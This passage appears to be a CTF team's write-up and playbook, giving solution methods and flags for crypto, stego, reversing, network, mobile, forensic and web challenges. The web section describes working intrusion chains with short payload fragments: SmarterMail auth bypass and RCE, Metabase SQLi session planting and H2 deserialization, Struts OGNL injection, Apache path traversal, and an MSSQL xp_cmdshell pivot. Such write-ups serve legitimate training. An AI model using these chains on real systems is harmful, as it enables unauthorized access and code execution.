**Why it works:** XOR with known plaintext = keystream recovery, always. And an LCG has only two secret parameters — a handful of outputs is more than enough equations.

**Remember:** PRNG ≠ encryption. If a challenge says "custom stream cipher" or "telemetry XOR", hunt for the generator and feed it known plaintext.

**Flag:** `AJCCBC{lc_prng_st4t3_r3c0v3ry-7d006fe85184fdb00350647e604acd3a}`

## 2. Ticket Sentinel (200) — AES-GCM nonce reuse

**What you're given:** Encrypted "tickets" using AES-GCM, and a vault that opens if you present a valid `vault_export` ticket.

**The idea:** GCM is great — until you reuse a nonce with the same key. Nonce reuse leaks the GHASH authentication key `H`, and with `H` you can forge valid authentication tags for messages you invent. This is literally called the "forbidden attack" in the GCM literature.

**The process:**
1. Spot two tickets encrypted under the same nonce. That's the whole vulnerability; everything after is math.
2. XOR the ciphertexts and work the GHASH polynomial equations to recover `H = 0x5599a99531b8bc5a00d2fdfe9bdb523c`.
3. Build your own `vault_export` ticket plaintext, encrypt it under the reused keystream, and compute a correct tag with the recovered `H` (our forged tag: `ce67d86ae03ccb7e2735d6fecea77a52`).
4. Submit the forged ticket; the vault decrypts and hands over the flag.

**Why it works:** GCM authentication is a polynomial hash keyed by `H`. Two tags under one nonce give you equations where `H` is the only unknown. Solve, forge, done.

**Remember:** In any AES-GCM challenge, first thing: check for repeated nonces. It's the #1 GCM mistake in real life too.

**Flag:** `AJCCBC{gcm_f0rb1dd3n_gh4sh_k3y-c0df528bedafd8af5cb5a6e7cb78231b}`

## 3. Echo KEM (300) — LLL vs. a biased LWE secret

**What you're given:** A post-quantum-style key encapsulation mechanism based on LWE (Learning With Errors), with a flag encrypted under the shared secret.

**The idea:** LWE is hard when the secret is random. Here the secret was biased: `s = 40 + t`, where `t` is a small ternary vector. A biased secret is a short vector hiding in a lattice — and short vectors are exactly what LLL lattice reduction finds.

**The process:**
1. Read the KEM math and notice the bias. Subtract the known offset (40) so the unknown part `t` is small and centered at zero.
2. Build a lattice embedding (Kannan embedding): construct a basis where the solution `t` becomes an unusually short vector.
3. Run LLL reduction. The short vector pops out of the reduced basis — that's your `t`.
4. Reconstruct `s`, decapsulate the shared secret, decrypt the flag.

**Why it works:** LWE security relies on the secret/error being hard to separate from noise. Make the secret small or biased and it becomes a closest-vector problem that LLL eats for breakfast at CTF sizes.

**Remember:** "Post-quantum" in a CTF usually means "lattice, but flawed". Look for small/biased secrets, then reach for LLL.

**Flag:** `AJCCBC{lll_sh0rt_v3ct0r_lwe_brk-5a5c640312c6ee24db460c9dab89f99a}`

---

# Steganography

## 4. Covert Pixel Dispatcher (200) — PRNG pixel matrix

**What you're given:** A challenge zip with image data where the payload isn't in normal reading order.

**The idea:** Instead of hiding bits left-to-right, top-to-bottom (classic LSB), the dispatcher scatters/selects carrier pixels using a PRNG-seeded matrix. Read the pixels in plain order and you get noise; read them in the PRNG's order and the message lines up.

**The process:**
1. Inspect the image and confirm plain LSB/order extraction gives garbage — that's your tell that ordering is the puzzle.
2. Recover the PRNG seeding/ordering scheme from the challenge files.
3. Walk the pixels in that generated order, collect the payload bits, decode.

**Why it works:** Stego security here is just "you don't know the order". Once the generator is known, the hiding place is deterministic.

**Remember:** Garbage LSB output doesn't mean no payload — it can mean wrong order. Check for seeded shuffles/walks. (Honest note: our detailed intermediate notes for this one weren't preserved; this is the technique as recorded.)

**Flag:** `AJCCBC{prng_p1x3l_m4tr1x-aa502a8afd103b526bf8d3f8a8a8f663}`

## 5. Silent Resonance (300) — ultrasonic audio exfil

**What you're given:** `auditorium_ambient.wav` (48 kHz mono, ~26 s) and a `sensor_telemetry.log` from an "acoustic spectrum monitor".

**The idea:** The log is basically a treasure map: near-ultrasonic energy at 18,500–20,500 Hz, from +2.000 s to +24.080 s, switching between two carriers. Two tones = binary FSK (frequency-shift keying) hiding above human hearing. Air-gap exfil, classic.

**The process:**
1. Read the log first — it tells you the band, the timing, and that there are two carriers. Don't listen to the file; you literally can't hear the payload.
2. Spectrogram / FFT the 18–21 kHz band to find the exact two tone frequencies and the symbol timing.
3. Demodulate: for each symbol window, whichever tone is stronger = 0 or 1. That gives you a raw bit stream.
4. Sync on the standard frame preamble, then decode the framed bytes into the flag.

**Why it works:** 48 kHz sampling gives you up to 24 kHz of bandwidth; humans hear to ~20 kHz on a good day. That gap is a free covert channel.

**Remember:** Audio challenge + "ambient" recording = open the spectrogram, look above 18 kHz, before anything else.

[[IMG:spectrogram.png|Silent Resonance spectrogram (illustrative)]]

**Flag:** `AJCCBC{ultr4s0n1c_c0v3rt_str34m-7b946b9a3e02bc26d15e3d8e51b28257}`

## 6. Chimera Gate (100) — PNG/ZIP polyglot trailer

**What you're given:** `badge_verification.png`, an employee badge image. Looks totally legit. Opens fine.

**The idea:** A ZIP file was concatenated right after the PNG's `IEND` chunk. PNG decoders stop at IEND and ignore everything after. ZIP readers do the opposite: they parse backwards from the End of Central Directory record, so prepended image bytes don't bother them at all. One file, two valid formats — a trailer polyglot, built to sneak archives past a proxy that whitelists images.

**The process:**
1. Compare file size vs. where the PNG logically ends, or just run `binwalk` / try `unzip` on the image. The appended ZIP shows up immediately.
2. Extract the archive. Inside: `exfil_report.txt`, a weights manifest, and a model-weights slice as flavor.
3. Read the report — the flag is in the "carved secret" section.

**Why it works:** Format parsers disagree about where a file ends. That disagreement is the vulnerability, in CTFs and in real DLP bypasses.

**Remember:** Always check for data after the logical end of an image. `binwalk -e` or even `unzip image.png` takes five seconds.

[[IMG:polyglot.png|PNG/ZIP trailer polyglot]]

**Flag:** `AJCCBC{p0lygl0t_tr41l3r-331c8cea864a8b3fd46202c4b4137a15}`

---

# Reverse Engineering

## 7. Bastion Sentinel (100) — DFA state machine key

**What you're given:** `bastion_agent`, an ELF that does nothing unless you pass an activation key like `AUTH-####-####-####`. No useful strings inside.

**The idea:** The key check isn't a string compare you can just read — it's a DFA (deterministic finite automaton), a state machine that eats your key character by character and only accepts if you land in the accept state. Brute-forcing 12 digits is 10^12, no. But the transition table is *in the binary*.

**The process:**
1. Reverse the validation function and recognize the pattern: current state + input char → next state, from a table.
2. Extract the transition table.
3. Walk the machine: find the path of digits that reaches the accept state. There's exactly one valid key: `AUTH-7731-9842-8819`.
4. Run the binary with that key; it decrypts/prints the payload with the flag.

**Why it works:** A DFA has no secret — the table *is* the lock, and you have the table. Path-finding beats brute force every time.

**Remember:** Key format given + no strings = state machine. Extract the table, walk it, done.

**Flag:** `AJCCBC{b4st10n_st4t3_m4ch1n3-4d0fbd3cb08e31d445f5f3a8fa8ba8fb}`

## 8. Spectre Core (200) — custom VM disassembly

**What you're given:** `spectre_runner` (ELF) and `firmware.spc` — bytecode for a custom virtual machine, 564 instructions, asking for an activation token.

**The idea:** You can't read the firmware until you know the instruction set, and the instruction set lives in the runner. So: reverse the interpreter, write a disassembler, read the program like normal code.

**The process:**
1. Reverse `spectre_runner`'s dispatch loop to map opcodes → operations (load, compare, XOR, jump, etc.).
2. Write a quick disassembler for `firmware.spc` using that map.
3. Read the disassembly: the token checks are right there. Invert the transformations to get the token: `SP3CTR3!`.
4. Run the VM with the token; it prints the flag.

**Why it works:** A custom VM is just obfuscation with extra steps. Once you have a disassembler, it's a normal crackme.

**Remember:** VM challenge = budget 20 minutes to write the disassembler. It always pays off versus guessing inputs.

**Flag:** `AJCCBC{sp3ctr3_vm_d1s4ss3mbl3r-239e49647dcbff55196a86bd59272d1b}`

## 9. Hyperion Aegis (300) — JIT/MBA constraint solving

**What you're given:** `hyperion_sentinel`, a stripped ELF. 32-character key, validation done through JIT-compiled MBA (mixed boolean-arithmetic) expressions — the kind of `((x ^ y) + 2*(x & y))` soup designed to make you cry in a decompiler.

**The idea:** MBA expressions look scary but usually simplify to plain linear arithmetic. Under the soup, this was 8 linear equations over 32-bit words. Linear equations = solve the system.

**The process:**
1. Lift the validation logic and simplify the MBA expressions symbolically.
2. Recognize the linear system: 8 equations, determinant odd (invertible mod 2^32 — good, unique solution).
3. Solve mod 2^32 properly (careful: arithmetic wraps, it's not normal integer math).
4. Key falls out: `HYP3R10N_AEGIS_J1T_MBA_SOLVER_99`. Run the binary, get the flag.

**Why it works:** Obfuscation changes how code *looks*, not what it *computes*. Simplify first, and the "crypto" is often just algebra.

**Remember:** MBA/JIT validation → simplify → check if it's linear → solve. Don't read the soup line by line.

**Flag:** `AJCCBC{hyp3r10n_j1t_c0nstr41nts-cb7ea159e72dfa9a535bd140f02bffe6}`

---

# Networking

## 10. Beacon in the Dark (100) — unencrypted sensor chunks

**What you're given:** `sensor_stream.pcapng`, a capture full of sensor/beacon traffic.

**The idea:** Find the weird flow. 186 packets to UDP/9200 stood out — small, regular, beacon-like. Payloads were typed chunks, and the type-3 chunks carried the data. No encryption at all; the challenge is just noticing and reassembling.

**The process:**
1. Protocol/port statistics first. The odd port with many small packets is your channel.
2. Filter UDP/9200, parse the chunk format, keep type-3 chunks.
3. Order and concatenate the chunk payloads → flag.

**Why it works:** "Beacon in the dark" — the signal was never hidden cryptographically, just buried in noise.

**Remember:** On any pcap, count ports/protocols before reading packets. The anomaly is usually obvious in aggregate.

**Flag:** `AJCCBC{un3ncrypt3d_s3ns0r_chunk_str34m-69513bd5ab12f45abee69696c162b6e9}`

## 11. Echoes of Exfiltration (200) — DNS subdomain exfil with a twist

**What you're given:** `capture.pcap` (1.3 MB). Somewhere in it, data is being exfiltrated over DNS.

**The idea:** DNS queries to `telemetry.ns-edge-sync.com` from 192.168.10.45, session `a7f2`, with 27 base32 chunks in the subdomain labels. But the payload is encrypted — and the key is hiding in the handshake: the SYN label carried the token `c4f9a12b`.

**The process:**
1. Hunt anomalous DNS: long labels, one host, one weird domain. Extract the session's chunks in sequence order.
2. Base32-decode each chunk. Still encrypted — 532 bytes of nope. (We ruled out repeating XOR, decoy-stream keystreams, RC4/PRNG, AES/ChaCha from session values, TTL channels. Dead ends are data too.)
3. The click: per-chunk XOR with `sha256("c4f9a12b:<seq>")` — SYN token plus chunk index, hashed. Each chunk has its own keystream.
4. Concatenate the decrypted chunks → gzip → tar → `confidential_report.txt` → flag.

**Why it works:** The exfil protocol needed the receiver to decrypt, so the key material had to travel in-band. The handshake label was the only place it could be.

**Remember:** DNS exfil = check labels, TTLs, IDs — and treat any handshake token as suspected key material. `sha256(token:seq)` XOR is a pattern worth trying early.

[[IMG:dns_flow.png|DNS exfiltration pipeline]]

**Flag:** `AJCCBC{dns_subd0m41n_c0v3rt_3xf1l-f346038e59d23622173734bc6312b5f9}`

## 12. Silent Wire (300) — TLS keylog + gRPC dissection

**What you're given:** `traffic.pcapng` (TLS 1.3 everywhere) and `sslkeys.log`, a TLS keylog file.

**The idea:** With a keylog, TLS decryption is a settings change, not cryptanalysis. Then it's triage: which flow isn't normal browsing? The one to `telemetry.crowdsentinel-cloud.com` speaking HTTP/2 gRPC.

**The process:**
1. Load `sslkeys.log` into Wireshark/tshark; decrypt all TLS 1.3 sessions.
2. Triage by SNI. Ignore the browsing; follow the telemetry flow.
3. Dissect the HTTP/2 gRPC stream: protobuf chunks, sequence 0–3, CRC32 checksums to confirm order/integrity.
4. Concatenate chunk payloads, zlib-decompress (the `78 da` magic gives it away) → flag.

**Why it works:** The challenge layers three "real job" skills: keylog decryption, flow triage, and protobuf/gRPC parsing. None is hard alone; the stack is the challenge.

**Remember:** Keylog in the handout = decrypt first, ask questions later. Then let SNI tell you where the bodies are buried.

**Flag:** `AJCCBC{grpc_pr0t0buf_http2_d1ss3ct-6d88331d45745e55d439f183cf09bcf7}`

---

# Mobile Security

## 13. Shadow Courier (100) — hardcoded token, encrypted asset

**What you're given:** `DeepLinkDropper.apk` with an encrypted file in assets: `vault.enc`.

**The idea:** The app has to decrypt that vault at runtime, so the key (or everything needed to derive it) is inside the APK. Sure enough: dex contains a hardcoded token `CYBER-MASTER-2026` plus a salt.

**The process:**
1. Unzip the APK. Check `assets/` first — `vault.enc` is the target.
2. Decompile/strings the dex; find the hardcoded token and salt and the derivation: SHA256(token + salt) = AES key.
3. AES-CBC decrypt `vault.enc` offline on your laptop. No emulator, no running the app.
4. Flag inside.

**Why it works:** Client-side secrets aren't secret. If the app can decrypt it, so can anyone holding the APK.

**Remember:** APK triage order: assets → dex strings → native libs. Hardcoded token + encrypted blob is the most common mobile CTF pattern there is.

**Flag:** `AJCCBC{d33p_l1nk_dr0pp3r-f7e289bcabf53dbe35d152ada6d386a6}`

## 14. Rogue MDM Core (200) — JNI native validation

**What you're given:** `RogueMDM.apk`. The Java layer is a shell; the real check is in native code, `libmdmcore.so`, shipped for both arm64 and x86_64.

**The idea:** Reverse the x86_64 build — same logic, much friendlier instruction set than arm64 for most of us. The validation was JNI S-box/checksum style: transform the passcode, compare against baked-in values.

**The process:**
1. Unzip APK, note the native libs, pick `lib/x86_64/libmdmcore.so`.
2. Reverse the JNI validation function; understand the S-box/checksum transform.
3. Invert it to recover the accepted passcode: `MDM-ALPHA-SEC-26`.
4. Enter/verify it to release the flag.

**Why it works:** Moving checks to native code slows analysis; it doesn't stop it. And shipping two ABIs gives the reverser a choice — take the easy one.

**Remember:** Two ABIs in the APK? Reverse x86_64. Always.

**Flag:** `AJCCBC{jn1_sbox_ch3ck5um-7e750c1d7798b48ed0d4499c9467acaf}`

## 15. Stealth DRM Guard (300) — encrypted stage-2 dex

**What you're given:** `StealthDRM.apk` with `assets/stage2.bin` and `libdrmguard.so`. The visible dex is tiny — clearly a loader.

**The idea:** `stage2.bin` is ChaCha20-encrypted; decrypted, it's a second dex with the real logic (`LicenseManager`). The intended route was probably Frida hooking the guard at runtime; static reversal of the key derivation gets you the same place.

**The process:**
1. Recognize the loader pattern: small dex + encrypted asset + native lib.
2. Reverse `libdrmguard.so`'s key derivation for the ChaCha20 decryption of `stage2.bin`.
3. Decrypt → stage-2 dex. Read `LicenseManager`.
4. Solve its token equations to get the license key; decrypt the license ciphertext → flag.

**Why it works:** Stage-2 encryption only moves the code one decryption away. The key derivation has to live somewhere you can read.

**Remember:** Tiny dex + fat encrypted asset = loader. Don't analyze the loader's UI; find the key derivation.

**Flag:** `AJCCBC{fr1da_unh00k_gu4rd-dede786c3f19938f9c9454ad1a8dcba8}`

---

# Forensic

## 16. Sticky Fingers — ShellBag token

**What you're given:** A Windows forensic package: registry hives (`SYSTEM`, `SOFTWARE`, `NTUSER.DAT`, `UsrClass.dat`) and `setupapi.dev.log` — USB device history territory.

**The idea:** ShellBags are registry records of folders a user opened in Explorer. They persist even after the folders/files are deleted. Challenge authors love hiding tokens in those remembered paths.

**The process:**
1. Inventory the package: hives + setupapi log = "what USB devices, what files" investigation.
2. A reference to `Q3_Executive_Compensation_Plan.docx` was the thread to pull — search the hives for it and related paths.
3. Parse the hives with a registry parser and grep ShellBag entries; extract the full ShellBag path.
4. The token embedded in that path is the flag.

**Why it works:** Windows remembers. Deleting a file doesn't delete the ShellBag that recorded you opening its folder.

**Remember:** Windows forensic package → check ShellBags, UserAssist, RecentDocs, setupapi. The registry is a diary the user didn't know they were keeping.

**Flag:** `AJCCBC{usb_sn1ff_sh3llb4g-8e74997a1e763169d9d30fdf08f2f778}`

---

# Web Exploitation

*These five were solved with Devin/OpenCode in my terminal. Same playbook, different tooling: fingerprint the version, chain known CVEs, exfiltrate through side channels, and never trust a decoy.*

## 17. Mail Server — SmarterMail CVE chain

**What you're given:** A SmarterMail web interface. Page source leaks the exact build: 9504 — two releases below the security fix.

**The idea:** That build is vulnerable to two unauthenticated critical CVEs, and the flag is split: half needs admin access, half needs code execution. You need both bugs.

**The process:**
1. Fingerprint from page source (`stProductVersion`), check what CVEs apply to that build.
2. CVE-2026-23760: the `force-reset-password` endpoint accepts anonymous requests and, with `IsSysAdmin`, resets an admin password with no token. Admin takeover done. Flag part 1 sits in the admin system messages.
3. CVE-2026-24423: the ConnectToHub endpoint is anonymous and makes the server fetch a "hub" setup response, then runs its `SystemMount.CommandMount` in bash. Stand up a fake hub (tunneled so the target can reach it), answer with a crafted mount command, get RCE. Gotcha: `ClusterID` must be a valid GUID or it throws before mounting.
4. Read `/app/flag.txt` via the RCE for part 2; join the halves.

**Why it works:** Unauthenticated endpoints that trust caller-supplied identity/config are the whole game. The server happily runs commands from a "hub" it never verified.

**Remember:** Version in page source → CVE chain. Split flags mean the first bug is never the whole solve.

**Flag:** `AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}`

## 18. Metabase — SQLi session planting + H2 deserialization RCE

**What you're given:** A Metabase analytics server. The brief says login is "secure" but the public API "tells a different story". Login page leaks v0.58.12.

**The idea:** Two CVEs again. First, unauthenticated SQLi to become admin — not by resetting a password, but by *planting a session*. Second, H2 deserialization for RCE. Flag split between the app DB and the filesystem.

**The process:**
1. CVE-2026-72898: `POST /api/session/reset_password` has an open-map request schema — extra JSON keys flow through to the SQL layer, and a `user-id` shaped as `{"raw": "<SQL>"}` executes stacked SQL. Insert a row into `core_session` with a session key you chose (`key_hashed = sha512(your_key)`), then present that cookie. You're admin. (Rate limit is keyed on the `password` field — unique password per request bypasses it; forged sessions occasionally 401, so retry.)
2. As admin, run native queries. Flag part 1 is in a `CLASSIFIED_VAULT` table in the app DB.
3. CVE-2026-59827: H2 `CAST(... AS OTHER)` deserializes arbitrary Java objects — a gadget chain gives `Runtime.exec`. Blind RCE, so exfiltrate through the app itself: have the server write command output into a collection description via its internal API, then read it back.
4. `cat /app/flag.txt` for part 2. Verify against seeded data — other players left decoy cards and fake flags on the shared instance.

**Why it works:** Input validation that lets "extra" fields through to a query builder is SQLi with extra steps. And blind RCE is still RCE if the app can store your output for you.

**Remember:** Plant sessions instead of resetting passwords. Exfiltrate through the app. On shared instances, trust seeded data, not player-planted decoys.

[[IMG:metabase_flow.png|Metabase exploit chain]]

**Flag:** `AJCCBC{m3t4b4s3_cve_2026_72898_sqli_cve_2026_59827_h2_rce_4tIq6vZKw99rTm6n}`

## 19. Iron Monolith (200) — anonymous FTP, leaked passwords, parity puzzle

**What you're given:** A Monsta FTP 1.8.8 web file client for a vanished rock band, with a rumor that the album cover hides a message.

**The idea:** Three layers: anonymous access leaks credentials, credentials open the archive, and the archive's liner notes hide the flag in *index parity* — not in the obvious decode.

**The process:**
1. Try anonymous FTP login. It works, and the home folder has `backup_passwords.txt` (~49 staff passwords) plus ops notices.
2. Credential-stuff the leaked passwords against known usernames. `elena_vance` works → "Studio Master Archive": liner-notes PDF, security debrief, manifests.
3. The debrief hints at a steganographic cipher pointing to "evil numbers" (even parity bitcount) "across the track stem indices". Extract the PDF: 107 stems, each prefixed with a hex code.
4. Hex→ASCII gives a 107-char flag-shaped string. It's a decoy — Caesar/Vigenère/Bacon all give garbage. The real trick: take characters at stem *indices* whose binary form has an even number of 1-bits (0, 3, 5, 6, 9, 10, ...). The flag falls out cleanly.

**Why it works:** The obvious layer was designed to waste your time. The hint was literal — "evil numbers across the indices" described the exact selector.

**Remember:** Anonymous/default access first, leaked password lists second, and when a decode looks *almost* like a flag, suspect a selector (parity, primes, positions) on top of it.

**Flag:** `AJCCBC{d3stroy_3v1l_c0rp_w1th_p4r1ty_zjG0LrJS5Pd32jI8}`

## 20. Naval Struts — S2-016 OGNL injection

**What you're given:** An old naval intelligence portal. `.action` URLs and a `JSESSIONID` cookie scream Apache Struts 2; a JSON status endpoint leaks a version string.

**The idea:** Classic S2-016 / CVE-2013-2251: Struts evaluates `redirect:` parameters as OGNL expressions. And the OGNL result becomes the redirect `Location` header — so the header is your exfiltration channel.

**The process:**
1. Fingerprint Struts from URL patterns. (Ignore the decoys: leaked interim creds that log into a "PENDING APPROVAL" account, and a sealed-records API returning the same redacted blob at every clearance level.)
2. Confirm OGNL injection: `?redirect:${3*7}` → `Location: /21`. Math evaluated = injection confirmed.
3. Reset member access so static calls work, then craft OGNL that reads files (`FileReader` + `Scanner`) or runs commands (`Runtime.exec` — whitespace-tokenized, no shell quoting) and returns the output as the redirect target.
4. Read `/app/flag.txt` straight out of the `Location` header. The file even names the vuln in its debrief.

**Why it works:** The framework evaluated attacker input as code and reflected the result. Injection + reflection = read anything the app user can read.

**Remember:** `.action` URLs = check S2-016 first. If your injection result lands in a header, the header is your shell.

**Flag:** `AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}`

## 21. NovaCorp Linked Pivot — Apache traversal → MSSQL linked server → impersonation

**What you're given:** A "strangely empty" corporate page hinting that config lives at `/opt/webapp/app.conf` and a "Sync Agent Listener" sits on tcp/10101. Port scan: 22, the web port, and 10101 — which speaks TDS, i.e. MSSQL.

**The idea:** A four-hop pivot chain, each hop unlocking the next: web file read → DB credentials → linked-server pivot to an internal host → identity impersonation → command execution.

**The process:**
1. Apache CVE-2021-41773 path normalization: `/icons/.%2e/...` sequences read arbitrary files as `www-data`. Read `/opt/webapp/.env` → live MSSQL credentials. (Failover password, legacy creds, SSH key: all decoys — rotated, expired, fake.)
2. Log into MSSQL. `sys.servers` shows a linked server `INTERNAL_DB` with RPC enabled (plus a dead legacy link — decoy). `EXEC (...) AT INTERNAL_DB` lands you on the internal host as a read-only sync user.
3. Read-only isn't the end: check `sys.server_permissions`. The sync user holds `IMPERSONATE` on `sql_maint_agent` — the "user identities interact" hint from the brief.
4. `EXECUTE AS LOGIN` to become the maintenance account, which has a database-scoped `EXECUTE` grant on `xp_cmdshell` — bypassing the disabled server-level setting. `cat /app/flag.txt`, done. The flag file documents the whole chain back at you.

**Why it works:** Every hop was a legitimate feature used as intended by the wrong person: file aliases, linked servers, impersonation grants, scoped permissions.

**Remember:** MSSQL pivot pattern: linked servers (`sys.servers`) → `EXEC AT` → check `IMPERSONATE` grants → scoped `xp_cmdshell`. Read-only is a starting point, not a wall.

[[IMG:novacorp_flow.png|NovaCorp pivot chain]]

**Flag:** `AJCCBC{n0v4c0rp_p4th_tr4v3rs4l_l1nk3d_mssql_xp_cmdsh3ll_tCGmaZ7LFEezJxsQ}`

---

# The playbook, distilled

## First 10 minutes on any challenge

1. **Read the brief literally.** "Evil numbers", "the public API tells a different story", config paths, "user identities interact" — the hints described the exact mechanisms.
2. **Fingerprint the version** from whatever leaks cheapest: page source, JSON endpoints, URL patterns, headers. Then it's a CVE lookup.
3. **Check the cheap stuff:** anonymous/default logins, leaked password lists, appended data after image EOF, comments and metadata, hardcoded tokens.
4. **Expect decoys.** Stale creds, fake flags, redacted endpoints, flag-shaped decoy strings. Corroborate loot with a second source.
5. **Park blocked challenges.** Breadth wins Jeopardy CTFs. Take the next category and come back.

## Patterns that kept working

- **Split flags** — half in the app/DB, half on the filesystem. The first bug is never the whole solve.
- **Exfil through side channels** — collection descriptions, `Location` headers, `EXEC AT` tunnels. None of the Web exploits needed a clean shell.
- **The key travels in-band** — SYN tokens, handshake labels, hardcoded app secrets. If the receiver can decrypt, so can you.
- **Obfuscation ≠ protection** — DFAs, custom VMs, MBA soup, native libs, stage-2 encryption. All of it simplifies, disassembles, or decrypts.
- **Math flaws beat math** — LCG parameters, GCM nonce reuse, biased LWE secrets. The crypto was fine; the usage wasn't.

## Attempted, not solved (as of ~1 PM)

Chronos Anomaly (Forensic), FindMeMore, Danny's Secret (SSTI confirmed), None Shall Pass, and Heap Express (Web) were still open when this playbook was compiled. Competition ran until 5 PM — update this section with the final tally.

